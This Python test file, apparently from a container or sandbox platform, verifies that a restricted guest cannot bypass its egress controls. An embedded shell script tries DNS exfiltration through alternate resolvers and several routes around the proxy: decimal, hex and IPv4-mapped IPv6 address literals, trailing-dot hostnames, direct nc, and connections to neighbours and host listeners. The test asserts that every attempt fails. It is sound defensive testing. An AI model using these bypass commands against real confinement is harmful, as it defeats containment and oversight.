"""Probe direct restricted-guest bypasses with a public neighbour as a positive control."""

import ipaddress
import json
import socket
import subprocess
import threading
import uuid

from host_prerequisites import jailed

PROBE = """
probe() {{ name=$1; shift; "$@" >/dev/null 2>&1; echo "$name=$?"; }}
dev=$(ls /sys/class/net | grep -vx lo | head -n 1)
{body}
"""

RESTRICTED = """
probe dns_alternate_server /bin/busybox nslookup exfil-alternate.fixture.test 1.2.3.53
probe dns_namespace_server /bin/busybox nslookup exfil-namespace.fixture.test 172.30.0.1
probe tcp_direct_public /bin/busybox nc -w 2 1.2.3.4 80 </dev/null
echo restricted-quic | /bin/busybox nc -u -w 1 1.2.3.4 443 >/dev/null 2>&1
probe proxy_ipv4_mapped_ipv6 /bin/busybox wget -T 3 -Y on -O /dev/null 'http://[::ffff:1.2.3.4]/'
probe proxy_decimal_ipv4 /bin/busybox wget -T 3 -Y on -O /dev/null http://16909060/
probe proxy_hex_ipv4 /bin/busybox wget -T 3 -Y on -O /dev/null http://0x01020304/
probe proxy_trailing_dot /bin/busybox wget -T 3 -Y on -O /dev/null http://page.fixture.test./
probe neighbour_namespace /bin/busybox nc -w 2 {neighbour} 8080 </dev/null
probe host_listener /bin/busybox nc -w 2 {node} {port} </dev/null
/bin/busybox ip -6 addr add fd00:c::2/64 dev "$dev" >/dev/null 2>&1
probe ipv6_multicast /bin/busybox ping6 -c 2 -W 1 -I "$dev" ff02::1
probe ipv6_mapped_direct /bin/busybox nc -w 2 ::ffff:1.2.3.4 80 </dev/null
probe proxy_control /bin/busybox wget -T 3 -Y on -O /dev/null http://page.fixture.test/
"""

PUBLIC = """
echo public-quic | /bin/busybox nc -u -w 1 1.2.3.4 443 >/dev/null 2>&1
/bin/busybox nslookup control.fixture.test 1.2.3.53 >/dev/null 2>&1
probe restricted_namespace /bin/busybox nc -w 2 {restricted} 3128 </dev/null
probe own_node_listener /bin/busybox nc -w 2 {node} {port} </dev/null
probe restricted_node_listener /bin/busybox nc -w 2 {restricted_node} {port} </dev/null
probe fixture_link_listener /bin/busybox nc -w 2 10.44.0.1 {port} </dev/null
"""


def peer(lease, suffix):
    # The uplink of a confined attempt copies the node's own address.
    if not jailed():
        return "10.44.0.1"
    base = int(ipaddress.IPv4Address("100.127.0.0"))
    return str(ipaddress.IPv4Address(base + lease["slot"] * 4 + suffix))


def results(output):
    values = dict(line.split("=", 1) for line in output.splitlines() if "=" in line)
    return {name: int(code) for name, code in values.items()}


def run(session, root, report, instance, definition):
    def command(*args):
        return session.json(*args)

    def lease(value):
        path = session.root / "attempts" / value["attempt"] / "network.json"
        return json.loads(path.read_text())

    def shell(value, body, **fields):
        script = PROBE.format(body=body.format(**fields))
        return results(
            session.command(
                "exec", value["id"], "--", "/bin/sh", "-c", script, timeout=120
            )
        )

    def log(name):
        path = root / name
        return path.read_text() if path.exists() else ""

    # A host service on every node address, standing in for host proxies.
    listener = socket.socket()
    listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    listener.bind(("0.0.0.0", 0))
    listener.listen(16)
    listener.settimeout(0.2)
    port = listener.getsockname()[1]
    accepted = []
    ending = threading.Event()

    def accept():
        while not ending.is_set():
            try:
                connection, address = listener.accept()
            except TimeoutError:
                continue
            accepted.append(address[0])
            connection.close()

    acceptor = threading.Thread(target=accept)
    acceptor.start()
    try:
        command(
            "deploy",
            definition(
                "bypass-neighbour",
                "service",
                "mkdir -p /state; touch /state/ready; "
                "exec /bin/busybox httpd -f -p 8080 -h /state",
                egress="public",
            ),
            "--detach",
            "--request-id",
            str(uuid.uuid4()),
        )

        def neighbour_ready():
            value = command("workload", "inspect", "bypass-neighbour").get("instance")
            return (
                value if value and value["observed"].get("application_ready") else None
            )

        neighbour = session.wait(neighbour_ready, timeout=120)
        restricted_lease = lease(instance)
        neighbour_lease = lease(neighbour)
        assert "restricted" in restricted_lease["uplink"]
        restricted = shell(
            instance,
            RESTRICTED,
            neighbour=peer(neighbour_lease, 2),
            node=peer(restricted_lease, 1),
            port=port,
        )
        public = shell(
            neighbour,
            PUBLIC,
            restricted=peer(restricted_lease, 2),
            restricted_node=peer(restricted_lease, 1),
            node=peer(neighbour_lease, 1),
            port=port,
        )
        counters = json.loads(
            subprocess.run(
                [
                    "nsenter",
                    "-t",
                    str(restricted_lease["proxy"]["pid"]),
                    "-n",
                    "nft",
                    "-j",
                    "list",
                    "counters",
                    "table",
                    "netdev",
                    "capsid_guest",
                ],
                capture_output=True,
                check=True,
                timeout=10,
            ).stdout
        )
        counters = {
            row["counter"]["name"]: row["counter"]["packets"]
            for row in counters["nftables"]
            if "counter" in row
        }
        datagrams = log("udp-observed.log")
        questions = log("dns-questions.log")
        evidence = {
            "restricted_instance": instance["id"],
            "restricted_attempt": instance["attempt"],
            "neighbour_instance": neighbour["id"],
            "host_listener_port": port,
            "restricted": restricted,
            "public": public,
            "restricted_guest_counters": counters,
            "observed_datagrams": datagrams.splitlines(),
            "observed_dns_questions": sorted(set(questions.splitlines())),
            "host_listener_connections": accepted,
        }
        (report / "bypass-probes.json").write_text(
            json.dumps(evidence, indent=2) + "\n"
        )

        # Positive controls prove the observers can see each channel.
        assert restricted.pop("proxy_control") == 0, evidence
        assert "public-quic" in datagrams, evidence
        assert "control.fixture.test" in questions, evidence
        # Every restricted direct and literal bypass fails without reaching an observer.
        assert all(code != 0 for code in restricted.values()), evidence
        assert all(code != 0 for code in public.values()), evidence
        assert "restricted-" not in datagrams, evidence
        assert "exfil" not in questions, evidence
        assert accepted == [], evidence
        assert counters.get("ipv6", 0) > 0, evidence
    finally:
        ending.set()
        acceptor.join(timeout=3)
        listener.close()
        session.command("workload", "rm", "bypass-neighbour", timeout=120)
    return "restricted_guest_direct_dns_udp_ipv6_literal_neighbour_and_host_bypasses_denied"
